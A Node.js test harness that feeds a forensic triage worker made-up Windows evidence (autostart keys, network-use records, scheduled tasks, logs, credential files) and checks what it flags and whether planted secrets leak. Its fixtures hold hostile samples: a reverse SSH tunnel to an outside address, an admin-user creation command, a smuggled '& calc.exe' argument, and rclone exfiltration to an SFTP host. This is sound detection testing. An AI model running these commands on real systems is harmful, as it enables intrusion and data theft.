// Runs docs/worker.js in Node on a handful of made-up files and records, and prints which ones it calls ordinary.
// The readers are stand-ins that say what a test wants said. tests/test_ordinary.py reads it.
// Usage: node worker_ordinary.js <repo>
const path = require("path"), fs = require("fs");
const [root] = process.argv.slice(2);
if (typeof File === "undefined") process.exit(3); // needs Node 20 or later
global.window = {};
global.self = global;
for (const name of ["patterns.js", "worker.js"]) require(path.join(root, "docs", name));
const evidence = path.join(root, "docs", "evidence");
for (const f of fs.readdirSync(evidence).sort()) if (f.endsWith(".js") && !f.endsWith(".make.js")) require(path.join(evidence, f));
global.TRAWL_READ = {};
for (const [kind, reader] of Object.entries(window.TRAWL_READERS || {})) global.TRAWL_READ[kind] = new Function("return (" + reader.toString() + ")()")();
const T = Date.UTC(2026, 2, 7, 9) / 1000, SECRET = "Zx9-made-up-Q7", home = "C:\\Users\\sam\\AppData\\";
const starts = [home + "Local\\Discord\\beacon.exe", home + "Local\\Discord\\Update.exe", home + "Roaming\\Zoom\\svc_update.exe", home + "Roaming\\Zoom\\bin\\Zoom.exe", "C:\\ProgramData\\Adobe\\agent64.exe", "C:\\ProgramData\\Package Cache\\x\\beacon.exe"];
global.TRAWL_READ.registry = { read: () => ({ what: "made up", records: 1, events: starts.map((p, i) => ({ t: T + i, kind: "autostart", what: "Starts at sign-in", who: "sam", path: p, command: `"${p}" --hidden`, detail: "Run key " + i, from: "NTUSER.DAT" })) }) };
const senders = [["C:\\Users\\Public\\teams.exe", 4e9, 1], ["C:\\Program Files\\Zoom\\bin\\zoom.exe", 4e9, 1], ["C:\\Program Files\\Zoom\\bin\\slack.exe", 60e9, 1], ["C:\\ProgramData\\sync.exe", 4e9, 200]];
global.TRAWL_READ.srum = { read: () => ({ what: "made up", records: 1, events: senders.flatMap(([p, sent, hours]) => Array.from({ length: hours }, (_, i) => ({ t: T + i * 3600, kind: "network-use", what: "Sent", who: "sam", path: p, sent: sent / hours, received: 1000, detail: "", from: "SRUDB.dat" }))) }) };
const sites = ["https://evil.blob.core.windows.net/a.exe", "https://storage.googleapis.com/b.exe", "https://download.microsoft.com/c.exe"];
global.TRAWL_READ.logs = global.TRAWL_READ.evtx = { read: () => ({ what: "made up", records: 1, events: [
  ...sites.map((s, i) => ({ t: T + i, kind: "download", what: "Background transfer", who: "sam", path: "", host: s, detail: s, from: "Bits.evtx, event 59" })),
  ...["a", "b", "c"].map((n, i) => ({ t: T + 50 + i, kind: "service-installed", what: "Service installed", who: "", path: `C:\\Windows\\System32\\${n}svc.exe`, detail: `Name ${n}`, from: "System.evtx, event 7045" }))] }) };
const task = (exec, args = "") => `<?xml version="1.0"?>\n<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Date>2026-03-07T09:00:00</Date></RegistrationInfo><Actions><Exec><Command>${exec}</Command><Arguments>${args}</Arguments></Exec></Actions></Task>`;
const tasks = { root: ["C:\\backdoor.exe"], intel: ["C:\\Intel\\svc.exe", "-connect 203.0.113.9"], ssh: ["C:\\Windows\\System32\\OpenSSH\\ssh.exe", "-N -R 4444:127.0.0.1:3389 u@203.0.113.9"], build: ["C:\\Program Files\\Build\\MSBuild.exe", "C:\\Windows\\debug\\x.xml"],
  updater: ["C:\\Program Files\\Example\\updater.exe", "/background"] };
const cell = (x) => '"' + String(x).replace(/"/g, '""') + '"';
const still = [["Rank", "Kind", "Name", "Runs", "Where", "Account", "SetUpUtc", "Signed", "Running", "Why", "TurnOff"],
  ["first", "Service", "one", `powershell -c net user admin ${SECRET} /add`, "HKLM", "", "2026-03-07 09:00:00", "", "", "Made up", 'schtasks.exe /change /tn "one" /disable & calc.exe'],
  ...Array.from({ length: 120 }, (_, i) => ["look", "Service", "n" + i, "C:\\x.exe", "HKLM", "", "", "", "", "Made up", ""]), ...Array.from({ length: 7 }, (_, i) => ["ordinary", "Service", "o" + i, "C:\\x.exe", "HKLM", "", "", "", "", "", ""])];
const files = Object.entries({
  "C/Users/sam/NTUSER.DAT": "x", "C/Windows/System32/sru/SRUDB.dat": "x", "C/Windows/System32/winevt/Logs/System.evtx": "x",
  ...Object.fromEntries(Object.entries(tasks).map(([n, a]) => ["C/Windows/System32/Tasks/" + n, task(...a)])),
  "collection.json": JSON.stringify({ tool: "trawl-collect", version: "made up", looked: [{ id: "iis-logs", found: "many", copied: 0, bytes: 0 }] }),
  "Live/persistence.csv": still.map((r) => r.map(cell).join(",")).join("\r\n"),
  "C/Users/sam/.netrc": `machine a login b password ${SECRET}`, "C/etc/shadow": `root:${SECRET}:1`, "C/inetpub/wp-config.php": `define('DB', '${SECRET}');`, "C/Users/sam/.pgpass": `a:1:b:c:${SECRET}`, "C/inetpub/.htpasswd": `a:${SECRET}`, "C/etc/rsyncd.secrets": `a:${SECRET}`,
  "C/Users/sam/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt": `rclone config create r sftp host 192.0.2.1 user b pass ${SECRET}\nrclone copy C:\\Share r: --sftp-pass ${SECRET}\n`,
}).map(([p, body]) => ({ path: p, file: new File([body], p.split("/").pop()) }));
const R = window.JEB_RULES, on = new Set(R.defaultRegions), keep = (x) => !x.region || on.has(x.region);
const rules = { ...R, patterns: R.patterns.filter(keep), detectors: R.detectors.filter(keep), folderDetectors: R.folderDetectors.filter(keep) };
let id = 0;
const waiting = new Map();
const ask = (type, args) => new Promise((done, fail) => { waiting.set(++id, [done, fail]); global.onmessage({ data: { ...args, type, id } }); });
const stop = (message) => { console.error(message); process.exit(1); };
global.postMessage = async (data) => {
  if (data.type === "error") stop(data.message);
  if (data.id) { const [done, fail] = waiting.get(data.id); return data.error ? fail(new Error(data.error)) : done(data.result); }
  if (data.type !== "done") return;
  try {
    const found = (await ask("findings", {})).findings, ev = await ask("evidence", {}), all = await ask("tool", { tool: "collected", limit: 200 }), opened = {};
    for (const f of files) opened[f.path] = await ask("look", { path: f.path }).then((v) => JSON.stringify(v), (e) => e.message);
    const lists = await ask("tool", { tool: "lists", limit: 50 });
    process.stdout.write(JSON.stringify({ findings: found, still: ev.collector && ev.collector.still, opens: all.rows.filter((r) => r.open).map((r) => r.open),
      leaks: [...Object.entries({ ...opened, findings: JSON.stringify(found), still: JSON.stringify(ev), lists: JSON.stringify(lists) })].filter(([, v]) => v.includes(SECRET)).map(([k]) => k),
      named: await ask("named", { marks: [window.V ? 0 : 1] }) }));
    process.exit(0);
  } catch (e) { stop(String(e && e.stack || e)); }
};
window.JEB_WORKER();
global.onmessage({ data: { type: "load", files, rules, includeDeleted: false } });
